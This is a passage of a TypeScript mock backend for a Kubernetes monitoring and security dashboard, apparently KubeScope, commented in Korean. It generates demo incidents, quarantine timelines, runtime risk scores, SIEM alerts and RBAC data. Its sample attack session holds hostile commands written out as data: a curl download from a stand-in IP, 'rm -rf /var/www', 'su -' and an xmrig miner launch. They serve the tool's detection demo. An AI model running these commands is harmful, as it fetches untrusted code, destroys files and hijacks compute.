    const it = incidentList(new URLSearchParams([["from", iso(start - 1000)], ["to", iso(end)]])).items.find((i) => i.root.uid === rootUid);
    if (!it) throw new MockHttpError(404, "not_found", "그 구간에 장애가 없습니다");
    const findings: IncidentFinding[] = [];
    for (const m of it.members) {
      for (const reason of m.reasons) {
        const code = REASON_FINDING[reason];
        if (!code) continue;
        const warn = it.warnings?.find((x) => x.resource.uid === m.resource.uid);
        const data: Record<string, unknown> =
          code === "crash" ? { count: m.restarts, exitCodes: { "1": m.restarts } }
          : code === "oom" ? { count: m.oomKills, limit: "2Gi", limitBytes: 2 * 2 ** 30, peakBytes: 1.96 * 2 ** 30 }
          : code === "exit" ? { exitCode: 1, reason: "Error" }
          : { reason, message: warn?.message ?? reason, count: warn?.count ?? 1 };
        findings.push({ code, level: "cause", at: m.start, resource: m.resource, container: code === "scheduling" ? undefined : m.resource.name.replace(/-[a-z0-9]{5,10}(-[a-z0-9]{5})?$/, ""), data });
      }
    }
    // 장애 앞에 바뀐 ConfigMap 이 있으면 참고로 붙인다 (개요의 "문제가 시작되기 전에 설정이 바뀌었습니다" 와 같은 것)
    for (const c of changedConfigs(resources(new URLSearchParams([["limit", "500"]])).items)) {
      if (!c.affected.some((x) => x.root.uid === rootUid)) continue;
      const level = start - Date.parse(c.at) <= 30 * 60_000 ? "likely" : "context";
      findings.push({ code: "configmap", level, at: c.at, resource: c.resource, data: { keys: c.keys, hidden: c.keysHidden } });
      // 데모: 운영자가 KubeScope 에서 값을 고쳤다 (긴급 수정)
      findings.push({ code: "kubescope", level, at: c.at, data: { actor: "김운영", login: "kim.ops", action: "configmap.value.edit", target: `${c.resource.namespace}/${c.resource.name}`, key: c.keys[0] ?? "" } });
    }
    // 데모: 시작 직후 종료가 반복되는 장애는 2분 전 운영자가 kubectl 로 이미지를 바꿨다 (API 서버 감사 로그)
    if (it.reasons.some((r) => r.reason === "CrashLoopBackOff")) {
      findings.push({
        code: "k8saudit", level: "likely", at: iso(start - 2 * 60_000),
        data: {
          user: "lee.sre@acme.io", groups: ["sre-oncall", "system:authenticated"], command: "kubectl set", verb: "patch", resource: "deployments",
          namespace: it.root.namespace, name: it.root.name, sourceIP: "10.20.4.17",
          changes: [`spec.template.spec.containers[${it.root.name}].image=registry.example.com/${it.root.name}:hotfix-2`],
        },
      });
    }
    // 데모: 메모리로 죽은 장애는 25분 전 한도를 낮춘 커밋의 배포가 원인 후보다
    if (it.oomKills > 0) {
      const at = iso(start - 25 * 60_000);
      findings.push({
        code: "deploy", level: "likely", at, resource: { uid: "demo-argo-app", kind: "Application", namespace: "argocd", name: it.root.namespace },
        data: {
          revision: "9c41e7d2b8a05f6e3d17c2b94a6e01f5d8c3b72a",
          commit: {
            repo: "acme/deploy", sha: "9c41e7d2b8a05f6e3d17c2b94a6e01f5d8c3b72a", title: `${it.root.name} 메모리 한도 4Gi → 2Gi`, author: "park-dev", at,
            url: "https://github.com/acme/deploy/commit/9c41e7d", pulls: [{ number: 212, title: "비용 줄이기: 메모리 한도 조정", url: "https://github.com/acme/deploy/pull/212", author: "park-dev" }],
          },
        },
      });
    }
    const restarts = it.members
      .filter((m) => m.restarts > 0)
      .map((m) => ({ at: m.start, pod: m.resource, container: m.resource.name.replace(/-[a-z0-9]{5,10}(-[a-z0-9]{5})?$/, ""), reason: m.oomKills > 0 ? "OOMKilled" : "Error", exitCode: m.oomKills > 0 ? 137 : 1, count: m.restarts }));
    // 메모리로 죽은 파드는 한도까지 차오르다 재시작 때 떨어지는 모양을 보인다
    const oom = it.members.filter((m) => m.oomKills > 0);
    const [uFrom, uTo] = [start - 30 * 60_000, Math.min(clock(), end + 10 * 60_000)];
    const usageItems = oom.map((m) => {
      const points: [number, number, number][] = [];
      for (let t = uFrom; t <= uTo; t += 60_000) {
        const f = t < start ? 0.55 + 0.43 * ((t - uFrom) / (start - uFrom)) ** 2 : 0.45 + 0.1 * Math.min(1, (t - start) / (10 * 60_000));
        points.push([Math.round(t / 1000), Math.round((180 + 60 * Math.sin(t / 400_000)) * 1000), Math.round(f * 2 * 2 ** 30)]);
      }
      return { uid: m.resource.uid, namespace: m.resource.namespace, name: m.resource.name, deleted: false, points };
    });
    const usage = oom.length > 0 ? { from: iso(uFrom), to: iso(uTo), stepSeconds: 60, truncated: false, items: usageItems } : null;
    const containers = oom.map((m) => ({ pod: m.resource, name: "app", image: "", memoryLimitBytes: 2 * 2 ** 30, cpuLimitMicro: 1_000_000 }));
    return { from: iso(start), to: iso(end), findings, restarts, containers, usage, truncated: false };
  }

  /** 격리 목록의 그 파드 하나에 대한 사건 경과 (보안 → 격리된 파드 → 사건 경과) */
  function quarantineStory(uid: string) {
    const hit = incident();
    const item = quarantine(new URLSearchParams()).items[0];
    if (!hit || !item || hit.pod.uid !== uid) throw new MockHttpError(404, "not_found", "격리된 파드가 아닙니다");
    const at = (sec: number) => new Date(hit.at + sec * 1000).toISOString();
    const ev = (sec: number, action: string, process: string, parent: string, extra: Partial<Record<string, unknown>> = {}) => ({
      at: at(sec), policies: null, action, hook: "", process, parent, target: "", container: "storefront", uid: 10001, ...extra,
    });
    return {
      quarantine: item,
      life: [
        { at: new Date(hit.at - 6 * HOUR).toISOString(), kind: "created" as const, ref: hit.pod },
        { at: at(0), kind: "quarantined" as const, ref: hit.pod, by: "responder" },
        { at: at(35), kind: "replaced" as const },
      ],
      security: {
        state: "ok" as const,
        sources: ["kubescope", "tetragon"],
        events: [
          ev(-71, "POST", '/usr/bin/sh -c "echo; TERM=xterm-256color; exec bash"', "kubescope-terminal", { source: "kubescope", user: "dev-kim" }),
          ev(-58, "POST", "/usr/bin/id", "/usr/bin/bash"),
          ev(-50, "SIGKILL", "/usr/bin/bash", "/usr/bin/sh", { target: "/usr/bin/su", hook: "security_bprm_creds_for_exec", policies: ["privesc-block"] }),
          ev(-41, "SIGKILL", "/usr/bin/bash", "/usr/bin/sh", { target: "/usr/bin/curl", hook: "security_bprm_creds_for_exec", policies: ["runtime-guard-recon-block"] }),
          ev(-25, "POST", "/usr/bin/rm -rf /var/www", "/usr/bin/bash"),
        ],
        truncated: false,
        from: new Date(hit.at - HOUR).toISOString(),
        to: new Date(clock()).toISOString(),
      },
    };
  }

  /** 클러스터에 있는 도구와 켠 연동. 목 클러스터에는 Tetragon 만 있는 것으로 둔다. */
  function integrations(): IntegrationList {
    const mk = (id: string, name: string, state: "on" | "off" | "available", detected: boolean, adds: string, setup = "") => ({ id, name, state, detected, adds, setup });
    return {
      items: [
        mk("tetragon", "Tetragon", "on", true, "막은 실행과 격리된 파드의 사건 경과"),
        mk("prometheus", "Prometheus", "off", false, "48시간보다 앞의 사용량, 노드 사용 추이, CPU 스로틀링 근거", "prometheus.url"),
        mk("runtimeJudge", "런타임 판단기", "on", true, "파드 안 세션의 위험도"),
        mk("hubble", "Hubble", "off", false, "격리된 파드의 네트워크 흐름", "integrations.hubble.enabled, integrations.hubble.relay (기본 hubble-relay.kube-system.svc:80)"),
        mk("istio", "Istio", "off", false, "앱이 접근 로그를 남기지 않아도 사이드카(istio-proxy)의 접근 로그에서 웹 요청을 찾습니다", "integrations.istio.enabled (meshConfig.accessLogFile=/dev/stdout)"),
      ],
      builtin: ["kubescope"],
    };
  }

  /** 격리된 파드에서 있었던 세션의 판단. 격리 이야기와 같은 사건이다. */
  function judgements(q: URLSearchParams): RuntimeJudgement[] {
    const hit = incident();
    if (!hit || !nsMatcher(q)(hit.pod.namespace)) return [];
    const at = (sec: number) => iso(hit.at + sec * 1000);
    return [
      {
        session: "demo-1", namespace: hit.pod.namespace, pod: hit.pod.name, workload: "storefront", entry: "exec", level: "critical", score: 0.94,
        firstAt: at(-58), flaggedAt: at(-41), at: at(-25), started: at(-71), last: at(-25), securityTest: false,
        reasons: [
          { code: "privesc", score: 0.45, text: "권한 상승 도구를 실행함", match: "/usr/bin/su" },
          { code: "download", score: 0.3, text: "평소 쓰지 않던 내려받기 도구를 실행함", match: "/usr/bin/curl" },
          { code: "destroy", score: 0.19, text: "서비스 파일을 지움", match: "rm -rf /var/www" },
        ],
        commands: ["id", "su -", "curl http://203.0.113.9/a.sh", "rm -rf /var/www"],
        ref: hit.pod,
      },
    ];
  }

  /** 목에 없는 기능(채널, 감사, 네트워크 흐름)은 "아직 없음" 으로 답한다. 화면이 빈 상태를 그린다. */
  function empty(path: string, q: URLSearchParams): unknown {
    const { from, to } = span(q, 24 * HOUR);
    const window = { from: iso(from), to: iso(to) };
    if (path === "/security/runtime") return { state: "ok", ...window, items: judgements(q), hidden: 0, truncated: false, more: false };
    if (path === "/proposals") return { items: buildProposals(clock()) };
    if (path === "/network/flows") return { state: "not_configured", ...window, items: [], truncated: false };
    if (path === "/rooms/access") return { canAsk: false };
    if (path === "/access/audit/summary") return auditSummary(clock(), q.get("from") ?? "");
    if (path === "/access/audit/questions") return { items: buildQuestions(clock()), next: 0 };
    if (path === "/access/audit") return { items: buildTerminalAudit(clock(), q.get("type") ?? ""), next: 0 };
    if (["/channel-messages", "/channel-hooks", "/chat-links"].includes(path) || /^\/channels\/[^/]+\/hooks$/.test(path) || /^\/access\/users\/[^/]+\/tokens$/.test(path)) return { items: [] };
    return undefined;
  }

  /** Pod 마다 다른 물결. 어떤 Pod 는 측정이 빠진 구간이 있고, 어떤 Pod 는 값이 치솟는다. */
  function usage(pods: readonly Resource[], to: number, minutes: number, step: number): UsageResponse {
    const from = to - minutes * 60_000;
    const items = pods
      .filter((p) => p.kind === "Pod" && p.status !== "pending")
      .map((p) => {
        const seed = [...p.uid].reduce((a, c) => (a * 31 + c.charCodeAt(0)) % 997, 7);
        const points: [number, number, number][] = [];
        const n = Math.floor((minutes * 60) / step);
        for (let i = 1; i <= n; i += 1) {
          const f = i / n;
          if (seed % 5 === 0 && f > 0.45 && f < 0.6) continue;
          const wave = 1 + 0.25 * Math.sin(f * 14 + seed) + 0.1 * Math.sin(f * 61 + seed * 3);
          const spike = seed % 4 === 1 && f > 0.7 && f < 0.78 ? 3 : 1;
          points.push([Math.round((from + i * step * 1000) / 1000), Math.round((3 + (seed % 90)) * 1000 * wave * spike), Math.round((40 + seed) * 2 ** 20 * (0.85 + 0.15 * f) * (1 + 0.02 * wave))]);
        }
        return { uid: p.uid, namespace: p.namespace, name: p.name, deleted: false, points };
      });
    return { from: iso(from), to: iso(to), stepSeconds: step, truncated: false, items };
  }

  /** 수정안: 목록(열린 것·네임스페이스·대상으로 거르기), 하나, PR 상태, PR 검토. */
  function fixes(path: string, q: URLSearchParams): unknown {
    if (path !== "/fixes" && !path.startsWith("/fixes/")) return undefined;
    const { fixes: all, reviews, pulls, talks } = buildFixes(clock());
    if (path === "/fixes") {
      const ns = q.get("namespace"), kind = q.get("kind"), name = q.get("name");
      const items = all.filter((f) => (q.get("open") !== "true" || !f.terminal)
        && f.targets.some((t) => (!ns || t.namespace === ns) && (!kind || t.kind === kind) && (!name || t.name === name)));
      return { items };
    }
    const [, , id = "", sub] = path.split("/");
    const f = all.find((x) => x.id === id);
    if (!f) throw new MockHttpError(404, "not_found", "수정안이 없습니다");
    if (sub === "review") return reviews[id] ?? { review: null, reason: "no_pr" };
    if (sub === "talk") return talks[id] ?? { draft: "", open: false, manage: false, members: [], comments: [] };
    if (sub === "pull") return pulls[id] ?? { pull: null, reason: f.pr ? "not_linked" : "no_pr" };
    if (sub) throw new MockHttpError(404, "not_found", "없는 경로입니다");
    return f;
  }

  /** 경로와 질의를 받아 JSON 으로 내보낼 값을 돌려준다. 없는 경로는 404. */
  return function handle(pathname: string, q: URLSearchParams): unknown {
    const path = pathname.replace(/^\/api\/v1/, "").replace(/\/$/, "");
    // KUBESCOPE_MOCK_LOGIN=local|oidc 면 로그인 화면을 본다
    if (path === "/auth/me") {
      const login = (globalThis as { process?: { env: Record<string, string | undefined> } }).process?.env.KUBESCOPE_MOCK_LOGIN; // 데모는 브라우저라 process 가 없다
      return login === "local" || login === "oidc" ? { enabled: true, method: login, user: null } : { enabled: false, method: "", user: null };
    }
    if (path === "/meta") return meta();
    if (path === "/security/rbac/usage") {
      return { collected: true, since: new Date(Date.now() - 30 * 86400_000).toISOString(), days: 30, last: { "ServiceAccount:cicd/argocd-application-controller": new Date(Date.now() - 12 * 60_000).toISOString(), "ServiceAccount:cicd/runner": new Date(Date.now() - 3 * 86400_000).toISOString() } };
    }
    if (path === "/security/rbac") {
      const role = (uid: string, kind: string, namespace: string, name: string, rules: object[], risks: object[]) => ({ uid, kind, namespace, name, aggregated: false, rules, risks });
      const bind = (uid: string, kind: string, namespace: string, roleKind: string, roleName: string, role: string, subjects: object[]) => ({ uid, kind, namespace, name: uid, roleKind, roleName, role, subjects });
      return {
        at: new Date(clock()).toISOString(), collected: true,
        roles: [
          role("cr-admin", "ClusterRole", "", "cluster-admin", [{ apiGroups: ["*"], resources: ["*"], verbs: ["*"] }, { nonResourceURLs: ["*"], verbs: ["*"] }], [{ code: "all", named: false }]),
          role("cr-ci", "ClusterRole", "", "ci-deployer", [{ apiGroups: ["apps"], resources: ["deployments"], verbs: ["get", "patch"] }, { apiGroups: [""], resources: ["secrets"], verbs: ["get"], nameCount: 2 }], [{ code: "secrets", named: true }, { code: "workloads", named: false }]),
          role("cr-view", "ClusterRole", "", "view", [{ apiGroups: ["", "apps"], resources: ["pods", "deployments"], verbs: ["get", "list", "watch"] }], []),
          role("r-exec", "Role", "shop", "debug", [{ apiGroups: [""], resources: ["pods/exec"], verbs: ["create"] }], [{ code: "exec", named: false }]),
        ],
        bindings: [
          bind("crb-admin", "ClusterRoleBinding", "", "ClusterRole", "cluster-admin", "cr-admin", [{ kind: "Group", name: "system:masters" }]),
          bind("crb-argocd", "ClusterRoleBinding", "", "ClusterRole", "cluster-admin", "cr-admin", [{ kind: "ServiceAccount", name: "argocd-application-controller", namespace: "cicd" }]),
          bind("rb-ci", "RoleBinding", "shop", "ClusterRole", "ci-deployer", "cr-ci", [{ kind: "ServiceAccount", name: "runner", namespace: "cicd" }]),
          bind("rb-debug", "RoleBinding", "shop", "Role", "debug", "r-exec", [{ kind: "User", name: "kim@example.com" }, { kind: "Group", name: "oncall" }]),
          bind("rb-view", "RoleBinding", "shop", "ClusterRole", "view", "cr-view", [{ kind: "ServiceAccount", name: "u-11111111-1111-4111-8111-111111111111", namespace: "kubescope-users" }]),
          bind("rb-gone", "RoleBinding", "shop", "Role", "removed", "", []),
        ],
      };
    }
    if (path === "/security") return security(q);
    if (path === "/security/reach") {
      const map = reachMap(reachWorkloads(resolveAt(q)), iso(resolveAt(q)), nsMatcher(q), topUid(q.get("uid") ?? ""));
      // 정책을 지키는 것: 데모 클러스터의 cilium DaemonSet
      const ds = [...w.resources.values()].find((r) => r.ref.kind === "DaemonSet" && r.ref.namespace === "kube-system" && r.ref.name === "cilium");
      return { ...map, enforcement: { ...map.enforcement, enforcers: map.enforcement.enforcers.map((e) => ({ ...e, source: ds?.ref ?? null })) } };
    }
    if (path === "/security/policy-changes") return { from: iso(clock() - 7 * 86_400_000), to: iso(clock()), items: policyChanges(clock()).filter((c) => nsMatcher(q)(c.policy.namespace)), truncated: false };
    if (path === "/security/policy-changes/impact") return policyImpact(reachWorkloads(clock()), q.get("uid") ?? "");
    if (path === "/security/reach/preview") { // POST 의 본문을 body 로 받는다
      const r = reachPreview(reachWorkloads(clock()), iso(clock()), (JSON.parse(q.get("body") ?? "{}") as { yaml?: string }).yaml ?? "");
      if (typeof r === "string") throw new MockHttpError(400, "bad_request", r);
      return r;
    }
    if (path === "/manifest-hints") return manifestHints(reachWorkloads(clock()), q.get("namespace") ?? "");
    if (path === "/security/reach/matrix") return reachMatrix(reachWorkloads(resolveAt(q)), iso(resolveAt(q)), q.get("namespace"));
    if (path === "/security/reach/test") return reachTest(reachWorkloads(resolveAt(q)), iso(resolveAt(q)), JSON.parse(q.get("body") ?? "{}") as Parameters<typeof reachTest>[2]);
    if (path === "/cost") {
      if (q.get("part") !== "requests") return COST_MOCK;
      return { ...COST_MOCK, partial: true, workloads: [], summary: { ...COST_MOCK.summary, savings: 0, idle: 0, efficiency: null, measured: 0 } };
    }
    if (path === "/fixes/request") return { id: 1, hypothesis: "요청" };
    if (path === "/security/reach/check") {
      const r = reachCheck(reachWorkloads(resolveAt(q)), iso(resolveAt(q)), q);
      if (!r) throw new MockHttpError(404, "not_found", "보내는 워크로드를 찾을 수 없습니다");
      return r;
    }
    if (path === "/quarantine") return quarantine(q);
    // 보안 관제 요약 (실제로는 최고 관리자만)
    if (path === "/siem/rules") return { items: siemRules() };
    if (path === "/siem/settings") return { notifyMin: "", default: "medium" };
    if (path === "/siem/rules/fields") return { actions: ["pod.exec", "pod.exec.command", "configmap.value.view", "secrets.get", "node.shell", "login.failed"], namespaces: ["shop", "payments", "kube-system"], kinds: ["Pod", "secrets", "ConfigMap"] };
    if (path === "/siem/summary") return { open: 2, acked: 1, high: 1, events: 148, denied: 5 };
    if (path === "/siem/alerts") return { items: siemAlerts(clock()), next: 0 };
    if (path === "/siem/events") return { items: siemEvents(clock()), next: 0 };
    const sa = /^\/siem\/alerts\/(\d+)$/.exec(path);
    if (sa) {
      const alert = siemAlerts(clock()).find((x) => x.id === Number(sa[1]));
      if (!alert) return undefined;
      const at = (min: number) => new Date(clock() - min * 60_000).toISOString();
      const base = { source: "k8s-event", ref: "event:1", category: "runtime", action: "runtime.exec", actor: "system:serviceaccount:shop/web", actorKind: "serviceaccount", namespace: "shop", kind: "Pod", name: "web-7d9f-k8q", outcome: "allowed", severity: "high" as const };
      const events =
        alert.id === 1
          ? [
              { ...base, seq: 91, at: at(15), summary: "셸에서 /tmp/xmrig 실행", detail: { command: "/tmp/xmrig -o pool:3333" } },
              { ...base, seq: 92, at: at(14), action: "runtime.judge", summary: "런타임 판단 0.91 · 격리", detail: {} },
            ]
          : [{ ...base, seq: 93, at: at(20), source: "k8s-audit", category: "read", action: "secrets.get", actor: "guest", actorKind: "user", kind: "Secret", name: "db", outcome: "denied", summary: "Secret 읽기 거부", detail: {} }];
      const posts = alert.id === 3 ? [] : [{ channel: "ch-sec", channelName: "보안 알림", message: 900 + alert.id, status: "firing", at: alert.firstAt }];
      return { alert, events, posts };
    }
    if (path.startsWith("/quarantine/")) return quarantineStory(decodeURIComponent(path.slice("/quarantine/".length)));
    if (path === "/integrations") return integrations();
    if (path === "/channels" || path.startsWith("/channels/")) {
      const { channels, messages } = buildChannels(clock(), w.list.find((r) => r.ref.kind === "Pod" && r.ref.namespace === "shop" && r.app === "cart")?.ref.name ?? "cart");
      if (path === "/channels") return { items: channels };
      const m = /^\/channels\/([^/]+)\/messages$/.exec(path);
      if (m) {
        const list = messages[decodeURIComponent(m[1] ?? "")] ?? [];
        return { items: q.get("firing") === "true" ? list.filter((x) => x.kind === "alert" && x.status === "firing") : list, next: 0 };
      }
      if (/^\/channels\/[^/]+\/hooks$/.test(path)) return { items: [] };
    }
    const fix = fixes(path, q);
    if (fix !== undefined) return fix;
    const none = empty(path, q);
    if (none !== undefined) return none;
    if (path === "/incidents") return incidentList(q);
    if (path === "/incidents/evidence") return incidentEvidence(q);
    if (path === "/cluster/info") {
      const app = (name: string, chart: string, version: string) => ({ uid: `app-${name}`, kind: "Application", namespace: "argocd", name, chart, version, sync: "Synced", health: "Healthy", syncedAt: new Date(clock() - 26 * 3600_000).toISOString() });
      const chart = (name: string, version: string, appVersion: string, namespace: string, by: ReturnType<typeof app> | null) => ({ chart: name, version, appVersion, namespace, release: name, workloads: version ? 1 : 0, oldest: version ? new Date(clock() - 40 * 86_400_000).toISOString() : null, app: by, install: by ? `argo:${by.name}` : `helm:${namespace}/${name}` });
      const install = (id: string, namespace: string, by: ReturnType<typeof app> | null) => ({ id, app: by, workloads: resources(new URLSearchParams([["namespace", namespace], ["kind", "Deployment,StatefulSet,DaemonSet"], ["limit", "100"]])).items.map((r) => ({ uid: r.uid, kind: r.kind, namespace: r.namespace, name: r.name, status: r.status, reason: r.reason })) });
      const node = (name: string, kubelet: string, runtime: string) => ({ node: { uid: w.list.find((r) => r.ref.kind === "Node" && r.ref.name === name)?.ref.uid ?? `node-${name}`, kind: "Node", namespace: "", name }, kubelet, runtime, os: "Rocky Linux 10.1 (Red Quartz)", kernel: "6.12.0-124.56.1.el10_1.x86_64", arch: "amd64" });
      return {
        at: new Date(clock()).toISOString(),
        nodes: [
          { ...node("worker-1", "v1.35.5", "containerd://2.2.2"), reserved: { cpu: 3.4, cpuMax: 4, memory: 9.1 * 2 ** 30, memoryMax: 15.4 * 2 ** 30, pods: 38, podsMax: 110, partial: false } },
          { ...node("worker-2", "v1.35.2", "containerd://2.2.4"), reserved: { cpu: 1.2, cpuMax: 4, memory: 5.6 * 2 ** 30, memoryMax: 15.4 * 2 ** 30, pods: 21, podsMax: 110, partial: false } },
        ],
        components: [
          { role: "control", name: "API 서버", versions: ["v1.35.2"], pods: 1 },
          { role: "control", name: "etcd", versions: ["3.6.6-0"], pods: 1 },
          { role: "network", name: "Cilium (CNI)", versions: ["v1.19.4"], pods: 2 },
          { role: "network", name: "Cilium Envoy", versions: ["v1.36.6-1778235340-b87d1e32f522b33bd51701c6476d199326f01496"], pods: 2 },
          { role: "storage", name: "Longhorn (CSI)", versions: ["v1.11.2"], pods: 2 },
          { role: "addon", name: "Tetragon", versions: ["v1.8.0"], pods: 2 },
        ],
        charts: [
          chart("argo-cd", "9.5.16", "v3.4.2", "argocd", null),
          chart("cert-manager", "v1.21.2", "v1.21.2", "cert-manager", app("cert-manager", "cert-manager", "v1.21.3")),
          chart("grafana", "12.4.1", "13.0.1", "monitoring", app("kube-prometheus-stack", "kube-prometheus-stack", "86.0.1")),
          chart("kube-prometheus-stack", "", "", "monitoring", app("kube-prometheus-stack", "kube-prometheus-stack", "86.0.1")),
        ],
        installs: [
          install("helm:argocd/argo-cd", "argocd", null),
          install("argo:cert-manager", "cert-manager", app("cert-manager", "cert-manager", "v1.21.3")),
          install("argo:kube-prometheus-stack", "monitoring", app("kube-prometheus-stack", "kube-prometheus-stack", "86.0.1")),
        ],
      };
    }
    if (path === "/catalog/objects" && q.get("resource") === "customresourcedefinitions")
      return { items: ADDON_KINDS.map(([k, installer]) => ({ group: "apiextensions.k8s.io", resource: "customresourcedefinitions", namespace: "", name: `${k.resource}.${k.group}`, uid: `crd-${k.resource}`, createdAt: null, cells: {}, ...(installer ? { installer } : {}) })), nextCursor: null };
    if (path === "/catalog/kinds") return { items: [...CATALOG_KINDS, ...ADDON_KINDS.map(([k]) => k)], nextCursor: null };
    if (path === "/catalog/objects" && !ADDON_KINDS.some(([k]) => k.group === q.get("group") && k.resource === q.get("resource"))) {
      const all = graph(new URLSearchParams(q.get("namespace") ? { namespace: q.get("namespace") ?? "" } : {})) as { nodes: Array<{ uid: string; kind: string; namespace: string; name: string }> };
      return { items: graphObjects(all.nodes, q.get("group"), q.get("resource"), q.get("q") ?? ""), nextCursor: null };
    }
    if (path === "/catalog/objects") return { items: addonObjects(q.get("group") ?? "", q.get("resource") ?? "").filter((o) => nsMatcher(q)(o.namespace)), nextCursor: null };
    if (path === "/access/terminal/sessions") {
      const ago = (m: number) => new Date(Date.now() - m * 60_000).toISOString();
      return {
        sessions: [
          { session: "t-live", kind: "kubectl", started: ago(6), last: ago(1), commands: 4, changes: 1, denied: 0 },
          { session: "p-1", kind: "pod", target: "shop/web-7d9f-abc12", container: "app", started: ago(95), ended: ago(80), last: ago(80), reason: "ended", commands: 6, changes: 0, denied: 0 },
          { session: "t-1", kind: "kubectl", started: ago(240), ended: ago(212), last: ago(212), reason: "idle", commands: 12, changes: 2, denied: 1 },
          { session: "n-1", kind: "node", target: "kube-worker", started: ago(1500), last: ago(1490), commands: 3, changes: 0, denied: 0 },
        ],
      };
    }
    if (path.startsWith("/access/terminal/sessions/")) {
      const ago = (m: number) => new Date(Date.now() - m * 60_000).toISOString();
      return {
        lines: [
          { at: ago(238), type: "command", text: "kubectl get pods -n shop" },
          { at: ago(236), type: "command", text: "kubectl rollout restart deploy/web -n shop" },
          { at: ago(236), type: "change", text: "PATCH /apis/apps/v1/namespaces/shop/deployments/web" },
          { at: ago(230), type: "command", text: "kubectl delete pod web-7d9f-abc12", cancelled: true },
          { at: ago(225), type: "command", text: "kubectl get secret db -o yaml", approx: true },
          { at: ago(225), type: "denied", text: "GET /api/v1/namespaces/shop/secrets/db", reason: "Secret 값은 터미널에서 읽지 않습니다" },
        ],
      };
    }
    if (path === "/access/me") return ACCESS_ME;
    if (path === "/access/directory") return ACCESS_DIR;
    if (path === "/access/binder") return ACCESS_BINDER;
    if (path === "/access/clusters") return { items: [{ id: "default", local: true }, { id: "prod-east", local: false, createdAt: new Date(Date.now() - 86_400_000).toISOString(), createdBy: "root", lastSeen: new Date(Date.now() - 20_000).toISOString() }, { id: "staging", local: false, createdAt: new Date().toISOString(), createdBy: "root" }] };
    if (path === "/access/github")
      return {
        available: true, reason: "", permissions: { contents: "read", issues: "read", metadata: "read", pull_requests: "read" },
        apps: [{
          id: 123456, slug: "kubescope-demo", name: "KubeScope demo", owner: "example-org", url: "https://github.com/apps/kubescope-demo", installUrl: "https://github.com/apps/kubescope-demo/installations/new",
          permissionsUrl: "https://github.com/organizations/example-org/settings/apps/kubescope-demo/permissions", createdAt: new Date(Date.now() - 3 * 86_400_000).toISOString(), createdBy: "root", missing: [],
          installations: [{ id: 1, account: "example-org", selection: "selected", url: "https://github.com/organizations/example-org/settings/installations/1", suspended: false, repos: ["example-org/shop", "example-org/shop-deploy"], permissions: { contents: "read", issues: "read", metadata: "read", pull_requests: "read" } }],
        }],
      };
    if (path === "/access/requests") return accessRequests();
    // 노드 사용량: worker-1 은 메모리를 많이 쓰는 노드 (원형 그래프의 '높음' 을 보려고)
    if (path === "/usage/nodes") {
      const at = new Date(clock()).toISOString();
      return { items: [{ node: "worker-1", cpuMilli: 4300, memoryBytes: 56 * 2 ** 30, at }, { node: "worker-2", cpuMilli: 1800, memoryBytes: 21 * 2 ** 30, at }] };
    }
    // PVC 사용량: 첫 PVC 는 거의 찬 것으로 (85% 넘으면 호박색)
    if (path === "/usage/volumes") {
      const ns = q.get("namespace");
      const pvcs = w.list.filter((r) => r.ref.kind === "PersistentVolumeClaim" && (!ns || r.ref.namespace === ns));
      return { source: "prometheus", items: pvcs.map((r, i) => ({ namespace: r.ref.namespace, name: r.ref.name, usedBytes: Math.round((i === 0 ? 0.91 : 0.2 + ((i * 0.17) % 0.6)) * 10 * 2 ** 30), capacityBytes: 10 * 2 ** 30 })) };
    }
    if (path === "/usage/nodes/history") {
      const minutes = Number(q.get("minutes") ?? 360);
      const step = Math.max(60, Math.round((minutes * 60) / 180 / 60) * 60);
      const to = Math.floor(clock() / 1000);
      const from = to - minutes * 60;
      const series = (cpu: number, mem: number, phase: number) => {
        const points: Array<[number, number, number]> = [];
        for (let t = from; t <= to; t += step) {
          const wave = Math.sin(t / 1800 + phase);
          points.push([t, Math.round((cpu + wave * cpu * 0.3) * 1e6), Math.round((mem + wave * 2) * 2 ** 30)]);
        }
        return points;
      };
      return { from: new Date(from * 1000).toISOString(), to: new Date(to * 1000).toISOString(), stepSeconds: step, items: [{ node: "worker-1", points: series(4.3, 54, 0) }, { node: "worker-2", points: series(1.8, 21, 1.3) }] };
    }
    if (path === "/usage/pods") return usage(resources(new URLSearchParams([...q, ["kind", "Pod"], ["limit", "500"]])).items, clock(), 15, 60);
    if (path.startsWith("/resources/") && path.endsWith("/usage")) {
      const uid = decodeURIComponent(path.slice("/resources/".length, -"/usage".length));
      const minutes = Number(q.get("minutes") ?? 60);
      const root = resource(uid, q);
      const below = (r: Resource): Resource[] => (r.kind === "Pod" ? [r] : resource(r.uid, q).children.flatMap(below));
      return usage(below(root.resource), resolveAt(q), minutes, Math.max(30, Math.floor((minutes * 60) / 180 / 30) * 30));
    }
    if (path === "/namespaces") return namespaces(q);
    if (path === "/resources") return resources(q);
    if (path === "/resources/counts") return resourceCounts(q);
    if (path === "/rollouts") return rollouts(q);
    if (path.startsWith("/resources/") && path.endsWith("/paths")) {
      const found = pathsOf(w, decodeURIComponent(path.slice("/resources/".length, -"/paths".length)), new Date(resolveAt(q)).toISOString());
      if (!found) throw new MockHttpError(400, "bad_request", "Service 만 요청이 가는 길을 보일 수 있다");
      return found;
    }
    if (path.startsWith("/resources/") && path.endsWith("/story")) return story(decodeURIComponent(path.slice("/resources/".length, -"/story".length)), q);
    if (path.startsWith("/resources/")) return resource(decodeURIComponent(path.slice("/resources/".length)), q);
    if (path === "/problems/context") {
      const { items } = resources(new URLSearchParams([...q].filter(([k]) => k !== "status" && k !== "limit")));
      return { at: new Date(clock()).toISOString(), since: Object.fromEntries(items.map((r) => [r.uid, r.observedAt])), shared: [], changed: changedConfigs(items) };
    }
    if (path === "/graph") return graph(q);
    if (path === "/events") return events(q);
    if (path === "/changes") return changes(q);
    if (path === "/timeline") return timeline(q);
    throw new MockHttpError(404, "not_found", `없는 경로입니다: ${pathname}`);
  };
}

const GI_ = 1024 ** 3;
/** 비용 화면 (원화, 노드 방식). 줄일 곳·네임스페이스·버려진 저장소·남는 노드 */
const COST_MOCK = {
  price: { mode: "node", currency: "KRW", cpuHour: 0, memoryGbHour: 0, storageGbMonth: 120, nodeMonth: 420000, default: false },
  rates: { cpuHour: 19.2, memoryGbHour: 5.2, storageGbMonth: 120 },
  basis: { kind: "peak", since: new Date(Date.now() - 7 * 86_400_000).toISOString() },
  summary: { monthly: 1284000, compute: 1240000, storage: 44000, savings: 318000, idle: 526000, efficiency: 0.59, measured: 104, unmeasured: 6, unknownSize: 0 },
  workloads: [
